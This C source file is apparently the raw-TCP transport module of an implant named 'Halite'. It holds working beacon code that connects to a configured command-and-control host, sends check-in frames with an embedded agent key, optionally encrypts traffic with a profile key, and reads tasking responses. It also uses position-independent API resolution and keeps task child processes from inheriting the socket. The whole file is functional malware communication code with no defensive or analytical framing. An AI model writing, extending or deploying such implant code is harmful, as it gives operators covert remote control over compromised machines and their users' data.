#include <winsock2.h> /* must precede windows.h (pulled in via implant.h) */
#include <ws2tcpip.h>

#include "tcp.h"
#include "pic_api.h"
#include "pic_alloc.h"
#include "profile.h"
#include "transport.h"
#include "util.h"
#include "wire.h"
#include "wirecrypt.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>

/*
 * Minimal one-shot raw-TCP client: one connection per check-in, the whole
 * Halite frame (9-byte header + TLV stream) sent verbatim, the response frame
 * read the same way. No HTTP parsing — the server side is a bare accept
 * loop (ListenerManager kind "tcp"). The agent key rides in the frame
 * itself (CI_KEY / identity_put), since there are no headers to carry it.
 *
 * With the profile's crypt enabled there are no headers to shape, so the
 * whole frame is replaced on the wire by a length-prefixed nonce||ct blob
 * in BOTH directions (4-byte LE blob length, then the blob - mirroring
 * RawTcpHandler's read/write_crypt_unit); the bare 9-byte-header framing
 * is the legacy contract and stays byte-identical without crypt.
 *
 * Networking deliberately mirrors http.c: Winsock initialized once per
 * process (net_wsa_init), blocking connect with send/recv timeouts.
 */

/* Upper bound on a *declared* crypt-unit length (server: MAX_BODY +
 * nonce), bounding allocation before any body byte has arrived. */
#define TCP_MAX_CRYPT_UNIT (16u * 1024u * 1024u + 8u)

/* Receives exactly len bytes, or -1 on socket error/close/timeout. Each
 * recv is bounded by SO_RCVTIMEO set at socket creation. */
static int recv_exact(SOCKET s, void *out, size_t len)
{
    size_t got = 0;
    char *p = (char *)out;
    while (got < len) {
        int n = api.recv(s, p + got, (int)(len - got), 0);
        if (n > 0) {
            got += (size_t)n;
        } else if (n == 0) {
            return -1; /* orderly shutdown mid-frame */
        } else {
            int err = api.WSAGetLastError();
            if (err == WSAEINTR) {
                continue;
            }
            return -1; /* includes WSAETIMEDOUT / WSAEWOULDBLOCK */
        }
    }
    return 0;
}

/* send() on a blocking socket may transfer fewer bytes than requested;
 * loop until the whole frame is out, resuming after WSAEINTR. Returns 0 on
 * success, -1 on error (the beacon loop retries the whole check-in). */
static int send_all(SOCKET s, const void *data, size_t len)
{
    const char *p = (const char *)data;
    size_t sent = 0;
    while (sent < len) {
        int n = api.send(s, p + sent, (int)(len - sent), 0);
        if (n < 0) {
            if (api.WSAGetLastError() == WSAEINTR) {
                continue;
            }
            return -1;
        }
        if (n == 0) {
            return -1; /* a blocking send only returns 0 when len == 0 */
        }
        sent += (size_t)n;
    }
    return 0;
}

/*
 * Legacy raw-TCP exchange (no profile crypt): the bare frame out, the
 * response read via its 9-byte header's declared length.
 */
static int tcp_post_plain(SOCKET s, const void *body, size_t body_len,
                          transport_response *resp)
{
    if (send_all(s, body, body_len) != 0) {
        debug_log("tcp: send failed (err=%d)", api.WSAGetLastError());
        return -1;
    }
    debug_log("tcp: frame sent (%lu bytes)", (unsigned long)body_len);
    /* Response: one whole frame, header first (the declared body
     * length tells us how much more to read). */
    unsigned char header[WIRE_HEADER_LEN];
    transport_response out = {0, NULL, 0};
    int rc = -1;
    if (recv_exact(s, header, sizeof(header)) != 0) {
        debug_log("tcp: response header recv failed (err=%d)",
                  api.WSAGetLastError());
    } else if (header[0] != WIRE_MAGIC_0 || header[1] != WIRE_MAGIC_1 ||
               header[2] != WIRE_MAGIC_2) {
        debug_log("tcp: response has bad magic");
    } else if (header[3] != WIRE_VERSION) {
        debug_log("tcp: response wire version %u", header[3]);
    } else {
        uint32_t resp_len = (uint32_t)header[5] |
                            ((uint32_t)header[6] << 8) |
                            ((uint32_t)header[7] << 16) |
                            ((uint32_t)header[8] << 24);
        if (resp_len > IMPLANT_MAX_RESPONSE) {
            debug_log("tcp: response too large (%u bytes)", resp_len);
        } else {
            /* Hand the WHOLE frame (9-byte header + body) up:
             * handle_checkin_response runs wire_frame_parse on
             * resp->body, which requires the header - the same
             * convention as the http/dns transports (one frame per
             * body). Stripping the header here made every response
             * look malformed, so the issued agent id/key were never
             * applied and the server re-registered on each check-in. */
            size_t total = (size_t)resp_len + WIRE_HEADER_LEN;
            char *buf = (char *)xmalloc(total + 1);
            if (!buf) {
                debug_log("tcp: out of memory for response frame");
            } else {
                memcpy(buf, header, WIRE_HEADER_LEN);
                if (resp_len > 0 &&
                    recv_exact(s, buf + WIRE_HEADER_LEN,
                               resp_len) != 0) {
                    debug_log("tcp: response body recv failed (err=%d)",
                              api.WSAGetLastError());
                    xfree(buf);
                } else {
                    buf[total] = '\0';
                    /* Raw frames carry no status code: a well-formed
                     * response frame IS the acknowledgment. */
                    out.status = 200;
                    out.body = buf;
                    out.body_len = total;
                    debug_log("tcp: response received (%u bytes, kind %u)",
                              resp_len, header[4]);
                    rc = 0;
                }
            }
        }
    }
    *resp = out;
    return rc;
}

/*
 * Profile-crypt exchange: the whole frame is replaced by a length-
 * prefixed nonce||ct blob in both directions (mirrors the server's
 * RawTcpHandler crypt framing - a 4-byte LE blob length replaces the
 * frame's own now-encrypted declared-length field). The decrypted
 * response is handed up as a whole frame, exactly like the plain path.
 */
static int tcp_post_crypt(SOCKET s, const void *body, size_t body_len,
                          transport_response *resp)
{
    const uint8_t *key;
    profile_crypt_key(&key);

    /* Encrypt the frame into a fresh nonce||ct blob, length-prefixed. */
    uint8_t *blob = (uint8_t *)xmalloc(body_len + WIRECRYPT_NONCE_LEN);
    if (!blob) {
        debug_log("tcp: out of memory for crypt unit");
        return -1;
    }
    long blob_len = wirecrypt_encrypt(HALITE_PROFILE_CRYPT_MODE, key,
                                      (const uint8_t *)body, body_len,
                                      blob);
    if (blob_len < 0) {
        xfree(blob);
        debug_log("tcp: crypt mode %d invalid", HALITE_PROFILE_CRYPT_MODE);
        return -1;
    }
    uint8_t len_bytes[4] = {
        (uint8_t)(blob_len & 0xFF),
        (uint8_t)((blob_len >> 8) & 0xFF),
        (uint8_t)((blob_len >> 16) & 0xFF),
        (uint8_t)((blob_len >> 24) & 0xFF)
    };
    int rc = -1;
    if (send_all(s, len_bytes, sizeof(len_bytes)) != 0 ||
        send_all(s, blob, (size_t)blob_len) != 0) {
        debug_log("tcp: send failed (err=%d)", api.WSAGetLastError());
    } else {
        debug_log("tcp: crypt unit sent (%ld bytes)", blob_len);
        /* Response: 4-byte LE length, then the blob; decrypt to a frame. */
        unsigned char decl_bytes[4];
        transport_response out = {0, NULL, 0};
        if (recv_exact(s, decl_bytes, sizeof(decl_bytes)) != 0) {
            debug_log("tcp: crypt length recv failed (err=%d)",
                      api.WSAGetLastError());
        } else {
            uint32_t decl = (uint32_t)decl_bytes[0] |
                            ((uint32_t)decl_bytes[1] << 8) |
                            ((uint32_t)decl_bytes[2] << 16) |
                            ((uint32_t)decl_bytes[3] << 24);
            if (decl > TCP_MAX_CRYPT_UNIT || decl < WIRECRYPT_NONCE_LEN) {
                debug_log("tcp: crypt unit length %u out of range", decl);
            } else {
                uint8_t *in = (uint8_t *)xmalloc((size_t)decl + 1);
                if (!in) {
                    debug_log("tcp: out of memory for crypt unit");
                } else if (recv_exact(s, in, (size_t)decl) != 0) {
                    debug_log("tcp: crypt unit recv failed (err=%d)",
                              api.WSAGetLastError());
                    xfree(in);
                } else {
                    char *buf = (char *)xmalloc((size_t)decl + 1);
                    if (!buf) {
                        xfree(in);
                        debug_log("tcp: out of memory for decrypted frame");
                    } else {
                        long flen = wirecrypt_decrypt(HALITE_PROFILE_CRYPT_MODE,
                                                      key, in, (size_t)decl,
                                                      (uint8_t *)buf);
                        if (flen < 0) {
                            xfree(buf);
                            debug_log("tcp: crypt mode %d invalid",
                                      HALITE_PROFILE_CRYPT_MODE);
                        } else {
                            buf[flen] = '\0';
                            /* Raw frames carry no status code: a
                             * well-formed (decrypted) response frame IS
                             * the acknowledgment. */
                            out.status = 200;
                            out.body = buf;
                            out.body_len = (size_t)flen;
                            debug_log("tcp: crypt response received "
                                      "(%ld bytes)", flen);
                            rc = 0;
                        }
                    }
                    xfree(in);
                }
            }
        }
        *resp = out;
    }
    xfree(blob);
    return rc;
}

static int tcp_post(const implant_config *cfg, const void *body,
                    size_t body_len, const char *agent_key,
                    transport_response *resp)
{
    (void)agent_key; /* the key rides in the frame, not a header */

    /* Winsock is up: the beacon loop called the vtable's init() once - but
     * a failed init is not fatal, so re-check the slots before use. */
    if (!net_ws_ok()) {
        debug_log("tcp: ws2_32 slots unresolved");
        return -1;
    }
    /* Resolve host:port (IPv4 literal fast path, getaddrinfo fallback -
     * an unchecked inet_pton used to leave a DNS name at 0.0.0.0). The
     * socket family follows the resolved address. */
    struct sockaddr_storage addr;
    int addrlen = 0;
    if (net_resolve(cfg->host, cfg->port, SOCK_STREAM, &addr, &addrlen) != 0) {
        debug_log("tcp: cannot resolve %s", cfg->host);
        return -1;
    }

    SOCKET s = api.socket(((struct sockaddr_storage *)&addr)->ss_family,
                          SOCK_STREAM, 0);
    if (s == INVALID_SOCKET) {
        debug_log("tcp: socket() failed (err=%d)", api.WSAGetLastError());
        return -1;
    }
    net_sock_no_inherit(s); /* task children must not inherit the endpoint */

    /* Bound connect/send/recv; a stalled handshake surfaces as a WSA error
     * instead of hanging the beacon loop forever. */
    DWORD timeout = IMPLANT_NET_TIMEOUT;
    api.setsockopt(s, SOL_SOCKET, SO_SNDTIMEO, (const char *)&timeout, sizeof(timeout));
    api.setsockopt(s, SOL_SOCKET, SO_RCVTIMEO, (const char *)&timeout, sizeof(timeout));

    int rc = -1;
    debug_log("tcp: connecting to %s:%d ...", cfg->host, cfg->port);
    if (api.connect(s, (struct sockaddr *)&addr, addrlen) == 0) {
        debug_log("tcp: connected");
        if (HALITE_PROFILE_CRYPT_PRESENT) {
            rc = tcp_post_crypt(s, body, body_len, resp);
        } else {
            rc = tcp_post_plain(s, body, body_len, resp);
        }
    } else {
        debug_log("tcp: connect to %s:%d failed (err=%d)", cfg->host,
                  cfg->port, api.WSAGetLastError());
    }

    api.closesocket(s);
    return rc;
}

static void tcp_free_response(transport_response *resp)
{
    if (resp) {
        xfree(resp->body);
        resp->body = NULL;
        resp->body_len = 0;
        resp->status = 0;
    }
}

/* Unlimited, like HTTP: the raw socket carries whatever the beacon queue
 * holds (the server truncates oversized streams on ingest). */
static size_t tcp_request_limit(void)
{
    return 0;
}

const implant_transport transport_tcp = {
    .name            = "tcp",
    .init            = net_wsa_init,
    .post            = tcp_post,
    .free_response   = tcp_free_response,
    .request_limit   = tcp_request_limit,
};
